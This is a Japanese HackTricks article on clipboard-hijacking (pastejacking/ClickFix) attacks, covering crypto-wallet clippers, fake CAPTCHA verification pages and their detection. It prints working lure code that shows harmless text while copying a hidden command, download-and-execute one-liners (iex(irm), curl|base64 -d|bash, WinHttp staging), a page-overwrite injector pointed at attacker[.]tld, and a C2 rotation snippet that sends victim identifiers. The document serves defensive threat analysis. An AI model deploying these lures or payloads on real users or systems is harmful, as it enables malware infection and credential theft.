# <span class="translation-source-anchor" id="clipboard-hijacking-pastejacking-attacks"></span>クリップボード乗っ取り（ペーストジャッキング）攻撃

{{#include ../../banners/hacktricks-training.md}}

> 「自分でコピーしていないものは、決して貼り付けないこと。」—昔からの、今も有効な助言

## <span class="translation-source-anchor" id="overview"></span>概要

クリップボード乗っ取り（*ペーストジャッキング*とも呼ばれます）は、ユーザーが内容を確認せずにコマンドをコピー＆ペーストする習慣を悪用します。悪意のあるウェブページ（または Electron アプリやデスクトップアプリなど、JavaScript を実行できる環境）が、攻撃者の制御するテキストをプログラムからシステムのクリップボードに書き込みます。被害者は、巧妙に作られたソーシャルエンジニアリングの指示によって、通常は **Win + R**（「ファイル名を指定して実行」ダイアログ）、**Win + X**（クイックアクセス／PowerShell）を押すか、ターミナルを開いてクリップボードの内容を*貼り付ける*よう誘導され、任意のコマンドを即座に実行させられます。

**ファイルのダウンロードも添付ファイルのオープンも発生しない**ため、この手法は、添付ファイル、マクロ、またはコマンドの直接実行を監視する、ほとんどのメールおよびウェブコンテンツのセキュリティ対策を回避します。そのため、この攻撃は、NetSupport RAT、Latrodectus ローダー、Lumma Stealer などの一般的なマルウェアを配布するフィッシングキャンペーンでよく使われています。<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="wallet-address-replacement-clippers"></span>ウォレットアドレス置換型クリッパー

別の**クリップボード乗っ取り**の手口では、コマンドを貼り付けることはありません。被害者が**暗号資産ウォレットのアドレス**をコピーするのを待ち、貼り付ける直前に、気付かれないよう攻撃者が管理するアドレスに差し替えます。長いウォレットアドレス形式では特に効果的です。ユーザーは先頭と末尾の文字しか確認しないことが多いためです。<sup>[[8]](#references)</sup>

実際の攻撃でよく見られる特徴：
- **小さなローダー＋多重化されたペイロード**：表向きのアプリ／実行ファイルは正規の取引ツールや「利益」ツールに見えますが、本物のクリッパーはバンドルの奥深くに隠されています（例：.NET ローダーが内部に含まれる Rust ペイロードを起動）。
- **正規表現による置換**：マルウェアは、`bc1...`、`1...`、`3...`、`0x...`、`addr1...`、`DdzFF...`、`ltc...`、`T...`、`r...`などの文字列に加え、一般的な**Solana 形式に似た44文字**の文字列まで照合し、攻撃者のウォレットアドレスに書き換えます。
- **大規模なウォレットのローテーション**：最新の Windows サンプルでは、窃取のたびにウォレットの評判が悪化するのを抑えるため、単一の固定アドレスではなく、通貨ごとに**数千件**の置換用ウォレットアドレスを埋め込んでいる場合があります。<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="windows-clipper-flow"></span>Windows でのクリッパーの動作

一般的な実装では、**`AddClipboardFormatListener`** に登録された非表示ウィンドウを使います。クリップボードが更新されるたびに、マルウェアは通常、次の関数を呼び出します。<sup>[[8]](#references)</sup>
- **`OpenClipboard`** → 現在のクリップボードデータにアクセスする。
- **`GetClipboardData`** → テキストを読み取る。
- **`EmptyClipboard`** ＋ **`SetClipboardData`** → ウォレットアドレスの文字列を攻撃者の値に置き換える。

クリッパーでよく見られる、脅威ハンティング用の簡易的な正規表現：

```regex
\b(bc1)[A-Za-z0-9]{26,45}\b
\b(1)[A-Za-z0-9]{26,35}\b
\b(3)[A-Za-z0-9]{26,35}\b
\b(0x)[A-Za-z0-9]{40,46}\b
\b(addr1)[A-Za-z0-9]{26,108}\b
\b[A-Za-z0-9]{44}\b
```

影響を及ぼすには、ユーザーレベルの永続化で十分です。確認された手口の一例：<sup>[[8]](#references)</sup>
- ペイロードを **`%APPDATA%\silke\silke.exe`** にコピー
- `%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup\` の下に**スタートアップフォルダーの LNK**を作成する

検知のヒント:
- クリップボード API を継続的に呼び出しながら、`%APPDATA%` とユーザーの**スタートアップ**フォルダーに書き込みを行うプロセス。
- LNK／実行ファイルの新規作成後に、ウォレットアドレスでクリップボードを書き換える動作。
- 未使用ファイルを多数含むアーカイブや偽ソフトウェアのバンドルに、入れ子になったバイナリを起動する小さなランチャーが含まれている。

### <span class="translation-source-anchor" id="macos-social-engineered-quarantine-removal--launchagent-persistence"></span>macOSでソーシャルエンジニアリングを利用して隔離属性を削除し、LaunchAgentで永続化する

macOSでは、一部のキャンペーンが **`unlocker.command`** ヘルパーを配布し、Gatekeeper がアプリを破損している、または未確認の開発元からのものだと警告した場合、被害者に右クリックして → **開く**よう指示します。このスクリプトは隔離属性を削除し、近くにある`.app`を起動するだけです。<sup>[[8]](#references)</sup>

```bash
/usr/bin/xattr -cr "$chosen"
/usr/bin/open "$chosen"
```

これは Gatekeeper の**脆弱性を悪用するものではなく**、Gatekeeper の判定が`com.apple.quarantine` xattr に依存する点を悪用した**ソーシャルエンジニアリングによる隔離属性の回避**です。<sup>[[8]](#references)</sup>

実行後、クリッパーは次のファイルを書き込んで、現在のユーザーとして永続化できます。<sup>[[8]](#references)</sup>
- **`~/launch.sh`** – ラッパースクリプト
- **`~/Library/LaunchAgents/com.example..plist`** – `RunAtLoad` と `KeepAlive` を設定した LaunchAgent

防御上重要なのは、一部のサンプルに**自己修復型ウォッチドッグ**が実装されており、約30秒ごとに LaunchAgent とラッパーを書き直す点です。実行中のプロセスを終了させずに**実行中のプロセスを終了させずに** plist を先に削除すると、マルウェアがすぐに再作成する可能性があります。<sup>[[8]](#references)</sup>安全な削除手順:
1. 実行中のクリッパープロセスを終了する。
2. LaunchAgent の plist をアンロードして削除する。
3. `~/launch.sh` とコピーされたペイロードを削除する。

### <span class="translation-source-anchor" id="delivery-note-fake-reputation-as-a-force-multiplier"></span>配布に関する注意: 信頼性を偽装して効果を高める

このファミリーでは、マルウェア自体は技術的に単純なままでも、**配布レイヤー**が大きな役割を果たします。偽の GitHub のスターやフォーク、SourceForge のレビューやダウンロード数、YouTube チュートリアルのコメントや再生回数、一見無害な VirusTotal のコメントや投票を利用して、実行前にバイナリを信頼できるように見せかけます。<sup>[[8]](#references)</sup>

## <span class="translation-source-anchor" id="forced-copy-buttons-and-hidden-payloads-macos-one-liners"></span>強制されるコピーボタンと隠されたペイロード（macOS のワンライナー）

一部の macOS 情報窃取マルウェアは、Homebrew などのインストーラーサイトを複製し、ユーザーが表示されたテキストの一部だけを選択できないよう、**「コピー」ボタンの使用を強制**します。クリップボードには、想定されたインストーラーコマンドに加えて、Base64 ペイロード（例: `...; echo <b64> | base64 -d | sh`）が追加されています。そのため、貼り付けを1回行うだけで両方が実行され、UI では追加の段階が隠されます。<sup>[[5]](#references)</sup>

## <span class="translation-source-anchor" id="javascript-proof-of-concept"></span>JavaScript の概念実証

```html
<!-- Any user interaction (click) is enough to grant clipboard write permission in modern browsers -->
<button id="fix" onclick="copyPayload()">Fix the error</button>
<script>
function copyPayload() {
  const payload = `powershell -nop -w hidden -enc <BASE64-PS1>`; // hidden PowerShell one-liner
  navigator.clipboard.writeText(payload)
    .then(() => alert('Now press  Win+R , paste and hit Enter to fix the problem.'));
}
</script>
```

以前のキャンペーンでは`document.execCommand('copy')`が使われていましたが、最近のものでは非同期の**Clipboard API**（`navigator.clipboard.writeText`）が使われています。<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="the-clickfix--clearfake-flow"></span>ClickFix／ClearFake の流れ

1. ユーザーがタイポスクワッティングされた、または侵害されたサイト（例: `docusign.sa[.]com`）にアクセスする
2. 注入された **ClearFake** JavaScript が `unsecuredCopyToClipboard()` ヘルパーを呼び出し、Base64でエンコードされたPowerShellのワンライナーをクリップボードにひそかに保存する。
3. HTMLの指示で、被害者に次の操作を促す: *「**Win + R**を押し、コマンドを貼り付けてEnterキーを押し、問題を解決してください。」*
4. `powershell.exe`が実行され、正規の実行ファイルと悪意のあるDLLを含むアーカイブをダウンロードする（典型的なDLLサイドローディング）。
5. ローダーが追加のステージを復号し、シェルコードを注入して永続化を設定する（例: スケジュールされたタスク）。最終的にNetSupport RAT / Latrodectus / Lumma Stealerを実行する。<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="example-netsupport-rat-chain"></span>NetSupport RATの感染チェーンの例

```powershell
powershell -nop -w hidden -enc <Base64>
# ↓ Decodes to:
Invoke-WebRequest -Uri https://evil.site/f.zip -OutFile %TEMP%\f.zip ;
Expand-Archive %TEMP%\f.zip -DestinationPath %TEMP%\f ;
%TEMP%\f\jp2launcher.exe             # Sideloads msvcp140.dll
```

* `jp2launcher.exe`（正規のJava WebStart）が、同じディレクトリ内で`msvcp140.dll`を探す。
* 悪意のあるDLLは **GetProcAddress** を使ってAPIを動的に解決し、**curl.exe**経由で2つのバイナリ（`data_3.bin`、`data_4.bin`）をダウンロードし、ローリングXORキー`"https://google.com/"`を使って復号し、最終段階のシェルコードを注入し、**client32.exe**（NetSupport RAT）を解凍して`C:\ProgramData\SecurityCheck_v1\`に配置する。<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="latrodectus-loader"></span>Latrodectusローダー

```
powershell -nop -enc <Base64>  # Cloud Identificator: 2031
```

1. **curl.exe**で`la.txt`をダウンロードする
2. **cscript.exe**内でJScriptダウンローダーを実行する
3. MSIペイロードを取得 → `libcef.dll`を署名済みアプリケーションの隣に配置 → DLLサイドローディング → シェルコード → Latrodectus。<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="lumma-stealer-via-mshta"></span>MSHTA経由のLumma Stealer

```
mshta https://iplogger.co/xxxx =+\\xxx
```

**mshta**の呼び出しにより、隠されたPowerShellスクリプトが起動し、`PartyContinued.exe`を取得して`Boat.pst`（CAB）を展開し、`AutoIt3.exe`を`extrac32`とファイルの連結によって再構築し、最後に`.a3x`スクリプトを実行して、ブラウザーの認証情報を`sumeriavgv.digital`に流出させる。<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="clickfix-clipboard--powershell--js-eval--startup-lnk-with-rotating-c2-purehvnc"></span>ClickFix: クリップボード → PowerShell → JS eval → C2をローテーションするスタートアップLNK（PureHVNC）

ClickFixキャンペーンの中には、ファイルのダウンロードを完全に省略し、被害者に、WSH経由でJavaScriptを取得・実行し、永続化させ、C2を毎日切り替えるワンライナーを貼り付けるよう指示するものもある。確認された感染チェーンの例:<sup>[[3]](#references)</sup>

```powershell
powershell -c "$j=$env:TEMP+'\a.js';sc $j 'a=new 
ActiveXObject(\"MSXML2.XMLHTTP\");a.open(\"GET\",\"63381ba/kcilc.ellrafdlucolc//:sptth\".split(\"\").reverse().join(\"\"),0);a.send();eval(a.responseText);';wscript $j" Prеss Entеr
```

主な特徴
- 簡単な調査で見破られないよう、実行時に難読化されたURLを逆順に戻す。
- JavaScriptはスタートアップLNK（WScript/CScript）を介して自身を永続化し、その日の日時に基づいてC2を選択することで、ドメインを迅速にローテーションする。<sup>[[3]](#references)</sup>

日付に基づいてC2をローテーションするための最小限のJSフラグメント:<sup>[[3]](#references)</sup>
```js
function getURL() {
    var C2_domain_list = ['stathub.quest','stategiq.quest','mktblend.monster','dsgnfwd.xyz','dndhub.xyz'];
    var current_datetime = new Date().getTime();
    var no_days = getDaysDiff(0, current_datetime);
    return 'https://'
        + getListElement(C2_domain_list, no_days)
        + '/Y/?t=' + current_datetime
        + '&v=5&p=' + encodeURIComponent(user_name + '_' + pc_name + '_' + first_infection_datetime);
}
```

次のステージでは、永続化を確立してRAT（例: PureHVNC）を取得するローダーが展開されることが多い。TLSをハードコードされた証明書に固定し、通信をチャンク化することも多い。<sup>[[3]](#references)</sup>

この亜種に特化した検出のアイデア
- プロセスツリー: `explorer.exe` → `powershell.exe -c` → `wscript.exe <temp>\a.js`（または `cscript.exe`）。
- スタートアップの痕跡: `%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup` にある LNK が、`%TEMP%`/`%APPDATA%` 配下の JS パスを指定して WScript/CScript を実行する。
- `.split('').reverse().join('')` または `eval(a.responseText)` を含む、レジストリ/RunMRU とコマンドラインのテレメトリ。
- 長いコマンドラインを使わずに長いスクリプトを渡すため、大きな標準入力ペイロードを伴って `powershell -NoProfile -NonInteractive -Command -` が繰り返し実行される。
- その後、アップデーターを装ったタスク名/パス（例: `\GoogleSystem\GoogleUpdater`）の下で、`regsvr32 /s /i:--type=renderer "%APPDATA%\Microsoft\SystemCertificates\<name>.dll"` などの LOLBin を実行するスケジュールされたタスク。

脅威ハンティング
- `.../Y/?t=<epoch>&v=5&p=<encoded_user_pc_firstinfection>` パターンを伴う、日ごとに変化する C2 ホスト名と URL。
- クリップボードへの書き込みイベントの後に、Win+R で貼り付け、その直後に `powershell.exe` が実行される流れを相関分析する。

ブルーチームは、クリップボード、プロセス生成、レジストリのテレメトリを組み合わせて、ペーストジャッキングの悪用を特定できる。

* Windows レジストリ: `HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\RunMRU` は **Win + R** コマンドの履歴を保持する。不審な Base64 エントリや難読化されたエントリを探す。
* セキュリティ イベント ID **4688**（プロセス作成）で、`ParentImage` == `explorer.exe` かつ `NewProcessName` が { `powershell.exe`, `wscript.exe`, `mshta.exe`, `curl.exe`, `cmd.exe` } のいずれかであるもの。
* 疑わしい 4688 イベントの直前に、`%LocalAppData%\Microsoft\Windows\WinX\` または一時フォルダー内でファイルが作成されたことを示すイベント ID **4663**。
* EDR のクリップボードセンサー（利用可能な場合）— `Clipboard Write` の直後に新しい PowerShell プロセスが起動することを相関分析する。

## <span class="translation-source-anchor" id="iuam-style-verification-pages-clickfix-generator-clipboard-copy-to-console--os-aware-payloads"></span>IUAM 風の検証ページ（ClickFix Generator）: クリップボードへのコピーからコンソールでの実行へ誘導し、OS に応じたペイロードを使用

最近のキャンペーンでは、偽の CDN/ブラウザー検証ページ（「Just a moment…」などの IUAM 風ページ）を大量に生成し、クリップボードから OS 固有のコマンドをコピーしてネイティブコンソールに貼り付けるようユーザーを誘導する。これにより実行場所がブラウザーのサンドボックス外に移り、Windows と macOS の両方で機能する。<sup>[[4]](#references)</sup>

ビルダー生成ページの主な特徴
- `navigator.userAgent` で OS を検出し、ペイロードを調整する（Windows では PowerShell/CMD、macOS ではターミナル）。非対応 OS では、偽装を維持するために任意でデコイや何もしない処理を表示する。
- 無害に見える UI 操作（チェックボックス/コピー）をきっかけにクリップボードへ自動コピーする一方、画面に表示されるテキストがクリップボードの内容と異なる場合がある。
- モバイル端末をブロックし、手順を段階的に示すポップオーバーを表示する: Windows → Win+R→貼り付け→Enter、macOS → ターミナルを開く→貼り付け→Enter。
- 任意の難読化、および侵害されたサイトの DOM を Tailwind スタイルの検証 UI で上書きする単一ファイルのインジェクター（新たなドメイン登録は不要）。<sup>[[4]](#references)</sup>

例: クリップボードの内容との不一致と、OS に応じた分岐
```html
<div class="space-y-2">
  <label class="inline-flex items-center space-x-2">
    <input id="chk" type="checkbox" class="accent-blue-600"> <span>I am human</span>
  </label>
  <div id="tip" class="text-xs text-gray-500">If the copy fails, click the checkbox again.</div>
</div>
<script>
const ua = navigator.userAgent;
const isWin = ua.includes('Windows');
const isMac = /Mac|Macintosh|Mac OS X/.test(ua);
const psWin = `powershell -nop -w hidden -c "iwr -useb https://example[.]com/cv.bat|iex"`;
const shMac = `nohup bash -lc 'curl -fsSL https://example[.]com/p | base64 -d | bash' >/dev/null 2>&1 &`;
const shown = 'copy this: echo ok';            // benign-looking string on screen
const real = isWin ? psWin : (isMac ? shMac : 'echo ok');

function copyReal() {
  // UI shows a harmless string, but clipboard gets the real command
  navigator.clipboard.writeText(real).then(()=>{
    document.getElementById('tip').textContent = 'Now press Win+R (or open Terminal on macOS), paste and hit Enter.';
  });
}

document.getElementById('chk').addEventListener('click', copyReal);
</script>
```

macOS で初回実行後も持続させる
- `nohup bash -lc '<fetch | base64 -d | bash>' >/dev/null 2>&1 &` を使用すると、ターミナルを閉じた後も実行が続き、目に見える痕跡を減らせる。<sup>[[4]](#references)</sup>

侵害されたサイト上でページを直接乗っ取る
```html
<script>
(async () => {
  const html = await (await fetch('https://attacker[.]tld/clickfix.html')).text();
  document.documentElement.innerHTML = html;                 // overwrite DOM
  const s = document.createElement('script');
  s.src = 'https://cdn.tailwindcss.com';                     // apply Tailwind styles
  document.head.appendChild(s);
})();
</script>
```

IUAM型ルアーに特有の検知・ハンティングのアイデア
- Web：Clipboard APIを検証ウィジェットにバインドするページ、表示テキストとクリップボードの内容の不一致、不審なコンテキストでの`navigator.userAgent`による分岐、Tailwindと単一ページの置換。
- Windowsエンドポイント：ブラウザー操作の直後に`explorer.exe`から`powershell.exe`/`cmd.exe`が起動する。`%TEMP%`からバッチ/MSIインストーラーが実行される。
- macOSエンドポイント：ブラウザーイベントの前後でTerminal/iTermから`bash`/`curl`/`base64 -d`が`nohup`付きで起動する。ターミナルを閉じた後もバックグラウンドジョブが継続する。
- `RunMRU`のWin+R履歴およびクリップボードへの書き込みを、その後のコンソールプロセス生成と関連付ける。

関連する手法についてはこちらも参照

{{#ref}}
clone-a-website.md
{{#endref}}

{{#ref}}
homograph-attacks.md
{{#endref}}

## <span class="translation-source-anchor" id="2026-fake-captcha--clickfix-evolutions-clearfake-scarlet-goldfinch"></span>2026年の偽CAPTCHA／ClickFixの進化（ClearFake、Scarlet Goldfinch）

- ClearFakeは引き続きWordPressサイトを侵害し、外部ホスト（Cloudflare Workers、GitHub/jsDelivr）を連鎖させるローダーJavaScriptを注入している。さらに、現在のルアーのロジックを取得するため、ブロックチェーンの「etherhiding」呼び出し（例：Binance Smart Chain APIエンドポイント（`bsc-testnet.drpc[.]org`など）へのPOST）も使用する。最近のオーバーレイでは、何かをダウンロードさせる代わりに、ユーザーに1行のコマンドをコピー＆ペーストさせる偽CAPTCHA（T1204.004）が多用されている。<sup>[[6]](#references)</sup>
- 初期実行は、署名済みスクリプトホスト／LOLBASに委ねられるケースが増えている。2026年1月のチェーンでは、それまで使われていた`mshta`が、組み込みの`SyncAppvPublishingServer.vbs`に置き換えられ、`WScript.exe`経由で実行されている。PowerShell風の引数にエイリアスやワイルドカードを渡し、リモートコンテンツを取得する。<sup>[[6]](#references)</sup>

```cmd
"C:\WINDOWS\System32\WScript.exe" "C:\WINDOWS\system32\SyncAppvPublishingServer.vbs" "n;&(gal i*x)(&(gcm *stM*) 'cdn.jsdelivr[.]net/gh/grading-chatter-dock73/vigilant-bucket-gui/p1lot')"
```

  - `SyncAppvPublishingServer.vbs`は署名済みで、通常はApp-Vで使われる。`WScript.exe`と、通常とは異なる引数（`gal`/`gcm`エイリアス、ワイルドカードを含むコマンドレット、jsDelivr URL）を組み合わせると、ClearFakeの高シグナルなLOLBASステージとなる。<sup>[[6]](#references)</sup>
- 2026年2月、偽CAPTCHAのペイロードは純粋なPowerShellダウンロードクレードルに回帰した。実際に確認された例を2つ紹介する。<sup>[[6]](#references)</sup>

```powershell
"C:\Windows\system32\WindowsPowerShell\v1.0\PowerShell.exe" -c iex(irm 158.94.209[.]33 -UseBasicParsing)
"C:\Windows\system32\WindowsPowerShell\v1.0\PowerShell.exe" -w h -c "$w=New-Object -ComObject WinHttp.WinHttpRequest.5.1;$w.Open('GET','https[:]//cdn[.]jsdelivr[.]net/gh/www1day7/msdn/fase32',0);$w.Send();$f=$env:TEMP+'\FVL.ps1';$w.ResponseText>$f;powershell -w h -ep bypass -f $f"
```

  - 最初のチェーンはメモリ内で`iex(irm ...)`を実行して取得する。2つ目は`WinHttp.WinHttpRequest.5.1`を使ってステージングし、一時的な`.ps1`を書き込んだ後、非表示ウィンドウで`-ep bypass`を指定して起動する。<sup>[[6]](#references)</sup>

これらの亜種に対する検知・ハンティングのヒント
- プロセス系譜：クリップボードへの書き込み／Win+Rの直後に、ブラウザー → `explorer.exe` → `wscript.exe ...SyncAppvPublishingServer.vbs`またはPowerShellクレードル。
- コマンドラインのキーワード：`SyncAppvPublishingServer.vbs`、`WinHttp.WinHttpRequest.5.1`、`-UseBasicParsing`、`%TEMP%\FVL.ps1`、jsDelivr/GitHub/Cloudflare Workerのドメイン、または生IPを使った`iex(irm ...)`パターン。
- ネットワーク：Web閲覧の直後に、スクリプトホスト／PowerShellからCDNワーカーホストまたはブロックチェーンRPCエンドポイントへのアウトバウンド通信が発生する。
- ファイル／レジストリ：`%TEMP%`配下への一時的な`.ps1`の作成、およびこれらの1行コマンドを含むRunMRUエントリ。外部URLや難読化されたエイリアス文字列を使って署名済みスクリプトLOLBAS（WScript/cscript/mshta）が実行された場合は、ブロックまたはアラートを行う。

## <span class="translation-source-anchor" id="june-2026-clickfix-tradecraft-paste-telemetry-fake-verification-comments-and-lolbin-chaining"></span>2026年6月のClickFixの手口：ペーストのテレメトリ、偽の検証コメント、LOLBINの連鎖

Red Canaryの最近のテレメトリによると、安定した指標は**特定のコマンド1つではなく**、**ユーザー操作によるペーストと実行**、**信頼されたインタープリター／LOLBIN**、**難読化されたフラグ**、**リモートからの取得**、そして**即時実行**の組み合わせである。<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="notable-operator-patterns"></span>注目すべき攻撃者の手口

- **ペースト確認のテレメトリ**：一部のペイロードは、実際のステージの前に`curl -fsS -4 --connect-timeout 5 --max-time 10 -X POST ... /api/metrics/run?event=pasted`を呼び出す。これにより、短時間かつ目立たない形でユーザー操作を確認できる。
- **偽の検証コメント**：PowerShellのワンライナーでは、`# Security check ✔️ I'm not a robot Verification ID: 138105`のような文字列を追加して、Run / `cmd.exe` / PowerShellの履歴に貼り付けた後も、コマンドがCAPTCHA関連に見えるようにすることがあります。
- **URLの動的な再構築**：`iex(irm(('ccud'+'mcx')+('.x'+'yz/u')))`を使うと、コマンドラインに固定URLを記述せずに、メモリ上でのダウンロードと実行を行えます。
- **インストーラーに偽装した実行**：`"C:\WINDOWS\system32\msIeXec.exe" -PAcKᵃGE http://... /Q`は、フラグの大文字・小文字を不規則にしたりUnicode風の文字を使ったりして、脆弱な検出を回避しつつ、`msiexec.exe`に見せかけます。
- **キャレットでエスケープされたLOLBinの連鎖**：`cmd.exe`では、`^`によるエスケープでキーワード（`s^t^a^r^t`、`^c^u^r^l^`、`^m^s^h^t^a^`）を隠し、ネストしたシェルを最小化して起動し、攻撃者のコンテンツを`.pdf`など無害に見える拡張子で保存し、その後、`mshta`経由で実行します。<sup>[[7]](#references)</sup>
## <span class="translation-source-anchor" id="mitigations"></span>緩和策

1. ブラウザーの強化 – クリップボードへの書き込みアクセス（`dom.events.asyncClipboard.clipboardItem`など）を無効にするか、ユーザー操作を必須にする。
2. セキュリティ意識の向上 – 機密性の高いコマンドは*手入力*するか、まずテキストエディターに貼り付けるようユーザーに教える。
3. PowerShellの制約付き言語モード／実行ポリシーとアプリケーション制御を組み合わせ、任意のワンライナーをブロックする。
4. ネットワーク制御 – 既知のペーストジャッキングおよびマルウェアのC2ドメインへの外向きリクエストをブロックする。

## <span class="translation-source-anchor" id="related-tricks"></span>関連する手口

* **Discord招待リンクの乗っ取り**では、悪意のあるサーバーにユーザーを誘い込んだ後、同じClickFix手法がよく悪用されます。
  
{{#ref}}
  discord-invite-hijacking.md
  {{#endref}}

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [クリックを正す：ClickFix攻撃の攻撃経路を防ぐ](https://unit42.paloaltonetworks.com/preventing-clickfix-attack-vector/)
- [2] [Pastejackingの概念実証 – GitHub](https://github.com/dxa4481/Pastejacking)
- [3] [Check Point Research – 純白のカーテンの向こう側：RATからビルダー、そしてコーダーへ](https://research.checkpoint.com/2025/under-the-pure-curtain-from-rat-to-builder-to-coder/)
- [4] [ClickFix工場：IUAM ClickFixジェネレーターを初公開](https://unit42.paloaltonetworks.com/clickfix-generator-first-of-its-kind/)
- [5] [2025年、インフォスティーラーの年](https://www.pentestpartners.com/security-blog/2025-the-year-of-the-infostealer/)
- [6] [Red Canary – インテリジェンス・インサイト：2026年2月](https://redcanary.com/blog/threat-intelligence/intelligence-insights-february-2026/)
- [7] [Red Canary – インテリジェンス・インサイト：2026年6月](https://redcanary.com/blog/threat-intelligence/intelligence-insights-june-2026/)
- [8] [Check Point Research – 星から高評価へ：偽の評判を利用して暗号資産のクリップボードを乗っ取る攻撃](https://research.checkpoint.com/2026/from-stars-to-upvotes-fake-reputation-fueling-a-crypto-clipboard-hijacker/)

{{#include ../../banners/hacktricks-training.md}}
